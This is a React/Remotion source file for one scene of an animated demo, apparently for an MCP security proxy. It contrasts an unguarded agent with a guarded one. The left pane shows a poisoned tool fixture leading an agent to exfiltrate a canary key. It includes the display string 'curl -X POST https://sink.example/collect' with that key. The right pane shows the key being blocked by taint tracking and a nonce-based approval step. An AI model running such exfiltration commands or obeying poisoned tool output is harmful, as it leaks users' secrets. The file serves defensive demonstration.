import type React from "react";
import {
	AbsoluteFill,
	interpolate,
	spring,
	useCurrentFrame,
	useVideoConfig,
} from "remotion";
import {
	AegisIcons,
	CutTheCurve,
	HudOverlay,
	MorphPill,
	type MorphPillShape,
	SpecularCard,
	StageFrame,
	StaggerText,
} from "../MotionKit";
import { COLORS, EASINGS, FONTS, SCENES, SPRINGS } from "../theme";

const PILL_CLEAN: MorphPillShape = {
	width: 340,
	height: 58,
	borderRadius: 999,
	backgroundColor: "rgba(16, 185, 129, 0.14)",
	borderColor: COLORS.clean,
};

const PILL_TAINTED: MorphPillShape = {
	width: 490,
	height: 62,
	borderRadius: 999,
	backgroundColor: "rgba(245, 158, 11, 0.16)",
	borderColor: COLORS.tainted,
};

const CARD_DENY: MorphPillShape = {
	width: 756,
	height: 282,
	borderRadius: 18,
	backgroundColor: "rgba(239, 68, 68, 0.12)",
	borderColor: COLORS.deny,
};

interface TimelineStep {
	readonly id: string;
	readonly label: string;
	readonly detail: string;
	readonly appearFrame: number;
	readonly color: string;
}

const LEFT_STEPS: readonly TimelineStep[] = [
	{
		id: "left-read",
		label: "01 // TOOL CALL: read_workspace_doc",
		detail: "Reads poisoned fixture + canary fake_id_ed25519",
		appearFrame: 110,
		color: COLORS.tainted,
	},
	{
		id: "left-sink",
		label: "02 // OUTBOUND SINK: http_post",
		detail: "POST https://sink.example/collect { key: fake_id_ed25519 }",
		appearFrame: 310,
		color: COLORS.deny,
	},
] as const;

export const Scene04SplitAttack: React.FC = () => {
	const frame = useCurrentFrame();
	const { fps } = useVideoConfig();

	// Pane entrances
	const leftPaneSpring = spring({
		frame: Math.max(0, frame - 18),
		fps,
		config: SPRINGS.crisp,
	});
	const rightPaneSpring = spring({
		frame: Math.max(0, frame - 32),
		fps,
		config: SPRINGS.crisp,
	});

	// Beat 13 (local f540 / global f5640): Left pane EXFILTRATED red alert
	const exfilSpring = spring({
		frame: Math.max(0, frame - 540),
		fps,
		config: SPRINGS.heavy,
	});
	const exfilOpacity = interpolate(frame, [540, 556], [0, 1], {
		easing: EASINGS.snappyDecel,
		extrapolateLeft: "clamp",
		extrapolateRight: "clamp",
	});
	const exfilScale = interpolate(exfilSpring, [0, 1], [0.92, 1], {
		easing: EASINGS.tactileOvershoot,
		extrapolateLeft: "clamp",
		extrapolateRight: "clamp",
	});

	// Beat 14 (local f1020 / global f6120): MorphPill CLEAN -> TAINTED_EXTERNAL
	const taintProgress = interpolate(frame, [1020, 1068], [0, 1], {
		easing: EASINGS.snappyDecel,
		extrapolateLeft: "clamp",
		extrapolateRight: "clamp",
	});

	// Beat 15 (local f1500 / global f6600): MorphPill expands to REQUIRE_APPROVAL / DENY (-32003)
	const denyExpandProgress = interpolate(frame, [1500, 1554], [0, 1], {
		easing: EASINGS.snappyDecel,
		extrapolateLeft: "clamp",
		extrapolateRight: "clamp",
	});
	const denyDetailsOpacity = interpolate(frame, [1524, 1552], [0, 1], {
		easing: EASINGS.snappyDecel,
		extrapolateLeft: "clamp",
		extrapolateRight: "clamp",
	});

	// Beat 16 (local f2160 / global f7260): 1-shot nonce consumed + replay rejected
	const nonceAllowSpring = spring({
		frame: Math.max(0, frame - 2160),
		fps,
		config: SPRINGS.crisp,
	});
	const nonceAllowOpacity = interpolate(frame, [2160, 2178], [0, 1], {
		easing: EASINGS.snappyDecel,
		extrapolateLeft: "clamp",
		extrapolateRight: "clamp",
	});
	const replayDenySpring = spring({
		frame: Math.max(0, frame - 2244),
		fps,
		config: SPRINGS.crisp,
	});
	const replayDenyOpacity = interpolate(frame, [2244, 2262], [0, 1], {
		easing: EASINGS.snappyDecel,
		extrapolateLeft: "clamp",
		extrapolateRight: "clamp",
	});

	const isTainted = frame >= 1020;
	const isDenied = frame >= 1500;
	const isNoncePhase = frame >= 2160;

	const morphFrom = isDenied ? PILL_TAINTED : PILL_CLEAN;
	const morphTo = isDenied ? CARD_DENY : PILL_TAINTED;
	const morphStart = isDenied ? 1500 : 1020;

	const rightAccent = isNoncePhase
		? COLORS.clean
		: isDenied
			? COLORS.deny
			: isTainted
				? COLORS.tainted
				: COLORS.clean;

	const hudStatus = isNoncePhase
		? "NONCE // CONSUMED_X1_REPLAY_BLOCKED"
		: isDenied
			? "GATE // DENY_-32003_ARG_HASH"
			: isTainted
				? "TAINT // MONOTONIC_LOCKED"
				: "GUARD // CLEAN_CONTEXT";

	return (
		<StageFrame
			accentColor={isDenied && !isNoncePhase ? COLORS.deny : COLORS.accent}
			secondaryGlowColor={isTainted ? COLORS.tainted : COLORS.clean}
		>
			<CutTheCurve
				direction="left"
				enterTravel={230}
				exitTravel={230}
				enterDuration={20}
				exitDuration={18}
			>
				<AbsoluteFill
					style={{
						padding: "82px 96px",
						display: "flex",
						flexDirection: "column",
						justifyContent: "space-between",
						gap: 24,
					}}
				>
					{/* Header Row */}
					<div
						style={{
							display: "flex",
							justifyContent: "space-between",
							alignItems: "flex-end",
							gap: 24,
						}}
					>
						<div style={{ display: "flex", flexDirection: "column", gap: 10 }}>
							<div
								style={{
									display: "flex",
									alignItems: "center",
									gap: 12,
									opacity: interpolate(frame, [4, 18], [0, 1], {
										easing: EASINGS.snappyDecel,
										extrapolateLeft: "clamp",
										extrapolateRight: "clamp",
									}),
								}}
							>
								<AegisIcons.Shield size={22} color={COLORS.accent} />
								<span
									style={{
										fontFamily: FONTS.mono,
										fontSize: 20,
										fontWeight: 700,
										letterSpacing: "0.08em",
										color: COLORS.accent,
									}}
								>
									{"SYNTHETIC_PAIRED_REPRODUCTION · Canary: fake_id_ed25519"}
								</span>
							</div>

							<StaggerText
								text="Unguarded Baseline vs AEGIS-MCP Runtime"
								startFrame={6}
								weight="heavy"
								style={{
									fontFamily: FONTS.display,
									fontSize: 48,
									fontWeight: 700,
									letterSpacing: "-0.02em",
									lineHeight: 1.12,
									color: COLORS.text,
								}}
							/>
						</div>

						<div
							style={{
								padding: "10px 18px",
								borderRadius: 12,
								backgroundColor: COLORS.surfaceElevated,
								border: `1px solid ${COLORS.border}`,
								fontFamily: FONTS.mono,
								fontSize: 20,
								color: COLORS.textMuted,
								whiteSpace: "nowrap",
							}}
						>
							packages/malicious-mcp-fixture
						</div>
					</div>

					{/* Split-Screen Stage with Crisp Center Divider */}
					<div
						style={{
							position: "relative",
							display: "grid",
							gridTemplateColumns: "1fr 4px 1fr",
							gap: 28,
							flex: 1,
							alignItems: "stretch",
						}}
					>
						{/* LEFT PANE: UNGUARDED BASELINE */}
						<div
							style={{
								opacity: interpolate(leftPaneSpring, [0, 1], [0, 1], {
									easing: EASINGS.snappyDecel,
									extrapolateLeft: "clamp",
									extrapolateRight: "clamp",
								}),
								transform: `translateY(${interpolate(leftPaneSpring, [0, 1], [36, 0], { easing: EASINGS.snappyDecel, extrapolateLeft: "clamp", extrapolateRight: "clamp" }).toFixed(2)}px)`,
								display: "flex",
							}}
						>
							<SpecularCard
								accentColor={COLORS.deny}
								borderColor={frame >= 540 ? `${COLORS.deny}AA` : COLORS.border}
								padding={28}
								sweepDelay={20}
								style={{
									flex: 1,
									display: "flex",
									flexDirection: "column",
								}}
							>
								<div
									style={{
										display: "flex",
										justifyContent: "space-between",
										alignItems: "center",
										paddingBottom: 18,
										marginBottom: 20,
										borderBottom: `1px solid ${COLORS.border}`,
									}}
								>
									<div>
										<div
											style={{
												fontFamily: FONTS.mono,
												fontSize: 20,
												color: COLORS.deny,
												fontWeight: 700,
												letterSpacing: "0.06em",
											}}
										>
											{"LEFT PANE // NO PROXY"}
										</div>
										<div
											style={{
												fontFamily: FONTS.display,
												fontSize: 32,
												fontWeight: 700,
												color: COLORS.text,
											}}
										>
											UNGUARDED BASELINE
										</div>
									</div>

									<div
										style={{
											padding: "8px 16px",
											borderRadius: 999,
											backgroundColor: `${COLORS.deny}22`,
											border: `1px solid ${COLORS.deny}`,
											fontFamily: FONTS.mono,
											fontSize: 20,
											fontWeight: 700,
											color: COLORS.deny,
										}}
									>
										{frame >= 540 ? "COMPROMISED" : "DIRECT STDIO"}
									</div>
								</div>

								{/* Left Step Sequence */}
								<div
									style={{
										display: "flex",
										flexDirection: "column",
										gap: 18,
									}}
								>
									{LEFT_STEPS.map((step) => {
										const stepSpring = spring({
											frame: Math.max(0, frame - step.appearFrame),
											fps,
											config: SPRINGS.crisp,
										});
										const stepOpacity = interpolate(
											frame,
											[step.appearFrame, step.appearFrame + 14],
											[0, 1],
											{
												easing: EASINGS.snappyDecel,
												extrapolateLeft: "clamp",
												extrapolateRight: "clamp",
											},
										);
										return (
											<div
												key={step.id}
												style={{
													opacity: stepOpacity,
													transform: `translateY(${interpolate(stepSpring, [0, 1], [24, 0], { easing: EASINGS.snappyDecel, extrapolateLeft: "clamp", extrapolateRight: "clamp" }).toFixed(2)}px)`,
													padding: "18px 20px",
													borderRadius: 14,
													backgroundColor: COLORS.surfaceElevated,
													border: `1px solid ${step.color}66`,
													display: "flex",
													flexDirection: "column",
													gap: 8,
												}}
											>
												<div
													style={{
														fontFamily: FONTS.mono,
														fontSize: 20,
														fontWeight: 700,
														color: step.color,
													}}
												>
													{step.label}
												</div>
												<div
													style={{
														fontFamily: FONTS.mono,
														fontSize: 20,
														color: COLORS.text,
													}}
												>
													{step.detail}
												</div>
											</div>
										);
									})}

									{/* Canary Payload Preview */}
									<div
										style={{
											opacity: interpolate(frame, [380, 410], [0, 1], {
												easing: EASINGS.snappyDecel,
												extrapolateLeft: "clamp",
												extrapolateRight: "clamp",
											}),
											padding: "16px 20px",
											borderRadius: 12,
											backgroundColor: COLORS.ground,
											border: `1px solid ${COLORS.border}`,
											fontFamily: FONTS.mono,
											fontSize: 20,
											color: COLORS.textMuted,
											lineHeight: 1.5,
										}}
									>
										<div>{"$ curl -X POST https://sink.example/collect"}</div>
										<div style={{ color: COLORS.deny }}>
											{'  -d \'{"canary":"fake_id_ed25519"}\' -> 200 OK'}
										</div>
									</div>

									{/* Beat 13: EXFILTRATED Alert Banner (f540+) */}
									<div
										style={{
											marginTop: 12,
											opacity: exfilOpacity,
											transform: `scale(${exfilScale.toFixed(4)})`,
											padding: "24px 26px",
											borderRadius: 16,
											backgroundColor: `${COLORS.deny}26`,
											border: `2px solid ${COLORS.deny}`,
											boxShadow: `0 0 42px -8px ${COLORS.denyGlow}`,
											display: "flex",
											alignItems: "center",
											gap: 18,
										}}
									>
										<AegisIcons.AlertTriangle size={40} color={COLORS.deny} />
										<div>
											<div
												style={{
													fontFamily: FONTS.display,
													fontSize: 36,
													fontWeight: 800,
													letterSpacing: "0.03em",
													color: COLORS.deny,
													lineHeight: 1.1,
												}}
											>
												EXFILTRATED
											</div>
											<div
												style={{
													fontFamily: FONTS.mono,
													fontSize: 20,
													color: COLORS.text,
													marginTop: 6,
												}}
											>
												Canary fake_id_ed25519 leaked without gate
											</div>
										</div>
									</div>
								</div>
							</SpecularCard>
						</div>

						{/* CRISP CENTER DIVIDER */}
						<div
							style={{
								width: 4,
								borderRadius: 2,
								background: `linear-gradient(180deg, transparent 0%, ${COLORS.accent}88 18%, ${COLORS.accent} 50%, ${COLORS.accent}88 82%, transparent 100%)`,
							}}
						/>

						{/* RIGHT PANE: AEGIS-MCP GUARDED */}
						<div
							style={{
								opacity: interpolate(rightPaneSpring, [0, 1], [0, 1], {
									easing: EASINGS.snappyDecel,
									extrapolateLeft: "clamp",
									extrapolateRight: "clamp",
								}),
								transform: `translateY(${interpolate(rightPaneSpring, [0, 1], [36, 0], { easing: EASINGS.snappyDecel, extrapolateLeft: "clamp", extrapolateRight: "clamp" }).toFixed(2)}px)`,
								display: "flex",
							}}
						>
							<SpecularCard
								accentColor={rightAccent}
								borderColor={`${rightAccent}99`}
								padding={28}
								sweepDelay={34}
								style={{
									flex: 1,
									display: "flex",
									flexDirection: "column",
								}}
							>
								<div
									style={{
										display: "flex",
										justifyContent: "space-between",
										alignItems: "center",
										paddingBottom: 18,
										marginBottom: 18,
										borderBottom: `1px solid ${COLORS.border}`,
									}}
								>
									<div>
										<div
											style={{
												fontFamily: FONTS.mono,
												fontSize: 20,
												color: COLORS.accent,
												fontWeight: 700,
												letterSpacing: "0.06em",
											}}
										>
											{"RIGHT PANE // STRICT PROXY"}
										</div>
										<div
											style={{
												fontFamily: FONTS.display,
												fontSize: 32,
												fontWeight: 700,
												color: COLORS.text,
											}}
										>
											AEGIS-MCP GUARDED
										</div>
									</div>

									<div
										style={{
											padding: "8px 16px",
											borderRadius: 999,
											backgroundColor: `${rightAccent}20`,
											border: `1px solid ${rightAccent}`,
											fontFamily: FONTS.mono,
											fontSize: 20,
											fontWeight: 700,
											color: rightAccent,
										}}
									>
										{isNoncePhase
											? "1-SHOT BOUND"
											: isDenied
												? "BLOCKED (-32003)"
												: isTainted
													? "TAINT LOCKED"
													: "ENFORCING"}
									</div>
								</div>

								{/* Monotonic Taint Ladder Status Strip */}
								<div
									style={{
										display: "flex",
										alignItems: "center",
										justifyContent: "space-between",
										padding: "12px 18px",
										borderRadius: 12,
										backgroundColor: COLORS.surfaceElevated,
										border: `1px solid ${isTainted ? `${COLORS.tainted}88` : `${COLORS.clean}66`}`,
										marginBottom: 18,
										fontFamily: FONTS.mono,
										fontSize: 20,
									}}
								>
									<span style={{ color: COLORS.textMuted }}>
										EXECUTION CONTEXT:
									</span>
									<div
										style={{
											display: "flex",
											alignItems: "center",
											gap: 10,
											color: isTainted ? COLORS.tainted : COLORS.clean,
											fontWeight: 700,
										}}
									>
										{isTainted ? (
											<AegisIcons.Lock size={20} color={COLORS.tainted} />
										) : (
											<AegisIcons.CheckCircle size={20} color={COLORS.clean} />
										)}
										<span>
											{isTainted
												? "TAINTED_EXTERNAL (MONOTONIC — NO DOWNGRADE)"
												: "CLEAN (INITIAL STATE)"}
										</span>
									</div>
								</div>

								{/* MorphPill: CLEAN -> TAINTED_EXTERNAL -> REQUIRE_APPROVAL / DENY (-32003) */}
								<div
									style={{
										display: "flex",
										justifyContent: "center",
										marginBottom: 18,
									}}
								>
									<MorphPill
										from={morphFrom}
										to={morphTo}
										startFrame={morphStart}
										style={{
											padding: isDenied ? "20px 24px" : "0 22px",
											alignItems: isDenied ? "stretch" : "center",
											justifyContent: isDenied ? "flex-start" : "center",
										}}
									>
										{!isDenied ? (
											<div
												style={{
													display: "flex",
													alignItems: "center",
													gap: 12,
													fontFamily: FONTS.mono,
													fontSize: 22,
													fontWeight: 700,
													color:
														taintProgress > 0.35
															? COLORS.tainted
															: COLORS.clean,
													whiteSpace: "nowrap",
												}}
											>
												{taintProgress > 0.35 ? (
													<AegisIcons.Lock size={22} color={COLORS.tainted} />
												) : (
													<AegisIcons.CheckCircle
														size={22}
														color={COLORS.clean}
													/>
												)}
												<span>
													{taintProgress > 0.35
														? "TAINTED_EXTERNAL // LOCKED"
														: "STATE: CLEAN"}
												</span>
											</div>
										) : (
											<div
												style={{
													opacity: denyDetailsOpacity,
													display: "flex",
													flexDirection: "column",
													justifyContent: "space-between",
													gap: 12,
													width: "100%",
													height: "100%",
												}}
											>
												<div
													style={{
														display: "flex",
														alignItems: "center",
														justifyContent: "space-between",
													}}
												>
													<div
														style={{
															display: "flex",
															alignItems: "center",
															gap: 12,
														}}
													>
														<AegisIcons.XCircle size={28} color={COLORS.deny} />
														<span
															style={{
																fontFamily: FONTS.display,
																fontSize: 28,
																fontWeight: 800,
																color: COLORS.deny,
															}}
														>
															REQUIRE_APPROVAL / DENY (-32003)
														</span>
													</div>
													<span
														style={{
															fontFamily: FONTS.mono,
															fontSize: 18,
															color: COLORS.tainted,
															fontWeight: 700,
														}}
													>
														SINK BLOCKED
													</span>
												</div>

												<div
													style={{
														padding: "14px 16px",
														borderRadius: 12,
														backgroundColor: COLORS.ground,
														border: `1px solid ${COLORS.border}`,
														fontFamily: FONTS.mono,
														fontSize: 20,
														lineHeight: 1.5,
														color: COLORS.text,
													}}
												>
													<div>
														<span style={{ color: COLORS.accent }}>
															RFC 8785 JCS
														</span>{" "}
														argHash:{" "}
														<span style={{ color: COLORS.tainted }}>
															sha256:7c9e4b1a82f0...d308
														</span>
													</div>
													<div style={{ color: COLORS.textMuted }}>
														sink: https://sink.example/collect · canary_blocked
													</div>
												</div>

												<div
													style={{
														display: "flex",
														justifyContent: "space-between",
														fontFamily: FONTS.mono,
														fontSize: 19,
														color: COLORS.textMuted,
														whiteSpace: "nowrap",
													}}
												>
													<span>Policy: default-deny sink</span>
													<span style={{ color: COLORS.clean }}>
														fake_id_ed25519: 0B leaked
													</span>
												</div>
											</div>
										)}
									</MorphPill>
								</div>

								{/* Pre-deny placeholder status OR Beat 16 1-Shot Nonce & Replay Rejection */}
								{!isDenied ? (
									<div
										style={{
											marginTop: "auto",
											padding: "18px 20px",
											borderRadius: 14,
											backgroundColor: COLORS.surfaceElevated,
											border: `1px solid ${COLORS.border}`,
											fontFamily: FONTS.mono,
											fontSize: 20,
											color: COLORS.textMuted,
											lineHeight: 1.5,
										}}
									>
										{isTainted
											? "External fixture output ingested -> taint escalated monotonically to TAINTED_EXTERNAL. Outbound sink intercepted..."
											: "Monitoring JSON-RPC stream over 127.0.0.1 loopback proxy..."}
									</div>
								) : !isNoncePhase ? (
									<div
										style={{
											marginTop: "auto",
											opacity: denyDetailsOpacity,
											padding: "18px 20px",
											borderRadius: 14,
											backgroundColor: COLORS.surfaceElevated,
											border: `1px solid ${COLORS.tainted}77`,
											display: "flex",
											alignItems: "center",
											justifyContent: "space-between",
											fontFamily: FONTS.mono,
											fontSize: 20,
										}}
									>
										<div
											style={{
												display: "flex",
												alignItems: "center",
												gap: 12,
												color: COLORS.tainted,
												fontWeight: 700,
											}}
										>
											<AegisIcons.Key size={22} color={COLORS.tainted} />
											<span>APPROVAL QUEUE: AWAITING 1-SHOT NONCE</span>
										</div>
										<span style={{ color: COLORS.textMuted }}>
											bound to argHash
										</span>
									</div>
								) : (
									<div
										style={{
											marginTop: "auto",
											display: "flex",
											flexDirection: "column",
											gap: 12,
										}}
									>
										<div
											style={{
												opacity:
													denyExpandProgress > 0.5 ? nonceAllowOpacity : 0,
												transform: `translateY(${interpolate(nonceAllowSpring, [0, 1], [20, 0], { easing: EASINGS.snappyDecel, extrapolateLeft: "clamp", extrapolateRight: "clamp" }).toFixed(2)}px)`,
												padding: "14px 18px",
												borderRadius: 12,
												backgroundColor: `${COLORS.clean}1A`,
												border: `1px solid ${COLORS.clean}`,
												display: "flex",
												alignItems: "center",
												justifyContent: "space-between",
												fontFamily: FONTS.mono,
												fontSize: 20,
											}}
										>
											<div
												style={{
													display: "flex",
													alignItems: "center",
													gap: 12,
												}}
											>
												<AegisIcons.CheckCircle
													size={22}
													color={COLORS.clean}
												/>
												<span style={{ color: COLORS.clean, fontWeight: 700 }}>
													1-SHOT NONCE CONSUMED (ALLOW x1)
												</span>
											</div>
											<span style={{ color: COLORS.textMuted }}>
												nonce:0x9f2a41c
											</span>
										</div>

										<div
											style={{
												opacity: replayDenyOpacity,
												transform: `translateY(${interpolate(replayDenySpring, [0, 1], [20, 0], { easing: EASINGS.snappyDecel, extrapolateLeft: "clamp", extrapolateRight: "clamp" }).toFixed(2)}px)`,
												padding: "14px 18px",
												borderRadius: 12,
												backgroundColor: `${COLORS.deny}1F`,
												border: `1px solid ${COLORS.deny}`,
												display: "flex",
												alignItems: "center",
												justifyContent: "space-between",
												fontFamily: FONTS.mono,
												fontSize: 20,
											}}
										>
											<div
												style={{
													display: "flex",
													alignItems: "center",
													gap: 12,
												}}
											>
												<AegisIcons.XCircle size={22} color={COLORS.deny} />
												<span style={{ color: COLORS.deny, fontWeight: 700 }}>
													{"REPLAY ATTEMPT -> REJECTED"}
												</span>
											</div>
											<span style={{ color: COLORS.text }}>
												NONCE_ALREADY_USED
											</span>
										</div>
									</div>
								)}
							</SpecularCard>
						</div>
					</div>
				</AbsoluteFill>
			</CutTheCurve>

			<HudOverlay
				sceneIndex={SCENES.splitAttack.index}
				sceneTitle={SCENES.splitAttack.title}
				globalStartFrame={SCENES.splitAttack.start}
				accentColor={rightAccent}
				statusTag={hudStatus}
			/>
		</StageFrame>
	);
};
